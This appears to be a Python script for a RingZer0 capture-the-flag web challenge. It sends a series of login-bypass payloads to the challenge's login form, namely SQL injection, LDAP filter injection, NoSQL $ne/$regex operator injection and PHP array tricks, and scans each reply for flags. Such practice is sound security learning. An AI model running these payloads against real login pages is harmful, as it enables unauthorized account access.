#!/usr/bin/env python3
import re
from html import unescape

import requests

BASE = "http://challenges.ringzer0ctf.com:10124/"

TESTS = [
    ("baseline", [("username", "test"), ("password", "test")]),
    ("empty", [("username", ""), ("password", "")]),
    ("sql_or_both", [("username", "' or '1'='1"), ("password", "' or '1'='1")]),
    ("sql_or_user_comment", [("username", "admin' OR '1'='1' -- "), ("password", "x")]),
    ("sql_or_user_hash", [("username", "admin' OR '1'='1' #"), ("password", "x")]),
    ("sql_or_pass_comment", [("username", "admin"), ("password", "' OR '1'='1' -- ")]),
    ("ldap_star_both", [("username", "*"), ("password", "*")]),
    ("ldap_admin_star", [("username", "admin"), ("password", "*")]),
    ("ldap_filter_user", [("username", "*)(&"), ("password", "x")]),
    ("nosql_ne_arrays", [("username[$ne]", "x"), ("password[$ne]", "x")]),
    ("nosql_regex_arrays", [("username[$regex]", ".*"), ("password[$regex]", ".*")]),
    ("php_array_empty", [("username[]", ""), ("password[]", "")]),
    ("admin_password_array_ne", [("username", "admin"), ("password[$ne]", "x")]),
    ("admin_password_array_regex", [("username", "admin"), ("password[$regex]", ".*")]),
]


def normalize(text):
    text = re.sub(r"\s+", " ", unescape(text))
    return text.strip()


def extract_signal(text):
    flags = re.findall(r"FLAG-[A-Za-z0-9_@{}:;.,+/=\-]+", text)
    alerts = re.findall(r'<div class="alert[^"]*">(.*?)</div>', text, flags=re.S)
    title = re.search(r"<title>(.*?)</title>", text, re.S)
    body = normalize(text)
    return {
        "flags": flags,
        "alerts": [normalize(a) for a in alerts],
        "title": normalize(title.group(1)) if title else "",
        "wrong": "Wrong username or password" in text,
        "len": len(text),
        "snippet": body[:300],
    }


def main():
    s = requests.Session()
    for name, data in TESTS:
        r = s.post(BASE, data=data, timeout=10)
        sig = extract_signal(r.text)
        print(f"=== {name} ===")
        print(f"status={r.status_code} len={sig['len']} wrong={sig['wrong']} title={sig['title']!r}")
        print(f"alerts={sig['alerts']!r}")
        print(f"flags={sig['flags']!r}")
        print(f"snippet={sig['snippet']!r}")


if __name__ == "__main__":
    main()
